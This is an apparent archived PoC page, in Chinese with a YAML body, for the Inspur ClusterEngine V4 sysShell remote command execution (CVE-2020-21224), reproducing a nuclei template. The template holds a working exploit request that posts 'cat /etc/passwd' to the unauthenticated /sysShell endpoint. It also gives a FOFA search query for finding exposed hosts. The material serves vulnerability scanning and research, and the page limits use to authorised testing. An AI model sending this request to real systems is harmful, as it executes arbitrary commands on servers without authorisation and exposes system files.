---
title: 'inspur-clusterengine-rce: Inspur Clusterengine V4 SYSshell - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: inspur
product: Inspur Clusterengine V4 SYSshell
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/inspur-clusterengine-rce.yaml
biupoc_url: https://poc.biu.life/ti/T0CmMOjmoRlqFL8QwkWfzggyhpE4KuONRisYbLi-0uA6FKzJOvCzzNiwaWjEHgaHs4PW7c_gJTTxm8azlfV1TJpyaqtjDHLuLWMcp0zBQSR6T4Vtazth8Sj36F434xHV
references:
- https://nvd.nist.gov/vuln/detail/CVE-2020-21224
- https://beaglesecurity.com/blog/vulnerability/inspur-clusterengine-V4-0-rce.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/inspur-clusterengine-rce.yaml
- https://github.com/advisories/GHSA-h24g-qx52-8pp4
- https://osv.dev/vulnerability/CVE-2020-21224
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ClusterEngine_V4.0_Shell_cluster_RCE.json
- https://advisories.checkpoint.com/defense/advisories/public/2021/cpai-2020-3284.html/
---

# inspur-clusterengine-rce: Inspur Clusterengine V4 SYSshell - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T0CmMOjmoRlqFL8QwkWfzggyhpE4KuONRisYbLi-0uA6FKzJOvCzzNiwaWjEHgaHs4PW7c_gJTTxm8azlfV1TJpyaqtjDHLuLWMcp0zBQSR6T4Vtazth8Sj36F434xHV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Inspur Clusterengine V4 SYSshell
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Inspur Clusterengine V4 SYSshell was found and allows remote command execution by design.

## PoC

```yaml
id: inspur-clusterengine-rce

info:
  name: Inspur Clusterengine V4 SYSshell - Remote Command Execution
  author: ritikchaddha
  severity: critical
  description: Inspur Clusterengine V4 SYSshell was found and allows remote command execution by design.
  reference:
    - https://www.inspursystems.com/
    - https://github.com/MzzdToT/ClusterEngineV4.0sysShell_rce
    - https://nvd.nist.gov/vuln/detail/CVE-2020-21224
    - https://github.com/NS-Sp4ce/Inspur/tree/master/ClusterEngineV4.0%20Vul
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cve-id: CVE-2020-21224
    cwe-id: CWE-88
    cpe: cpe:2.3:a:inspur:clusterengine:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    fofa-query: title="TSCEV4.0"
    product: clusterengine
    vendor: inspur
  tags: inspur,clusterengine,rce,vuln

http:
  - raw:
      - |
        POST /sysShell HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=UTF-8
        Cookie: lang=cn

        op=doPlease&node=cu01&command=cat+/etc/passwd

    redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200a3724b31ca4494000b434ea17fdfd7e7bc0c757af26853ab016a6d38f5aa6c10221009dde0bc507826fb22ea5658e232d7731cb36cfd48eed6996d1e454f9dba05681:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_inspur-clusterengine-rce-inspur-clusterengine-v4-sysshell-remote-command-execution.yaml`](../../pocs/2025/2025_inspur-clusterengine-rce-inspur-clusterengine-v4-sysshell-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/inspur-clusterengine-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-21224
- https://beaglesecurity.com/blog/vulnerability/inspur-clusterengine-V4-0-rce.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/inspur-clusterengine-rce.yaml
- https://github.com/advisories/GHSA-h24g-qx52-8pp4
- https://osv.dev/vulnerability/CVE-2020-21224
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ClusterEngine_V4.0_Shell_cluster_RCE.json
- https://advisories.checkpoint.com/defense/advisories/public/2021/cpai-2020-3284.html/
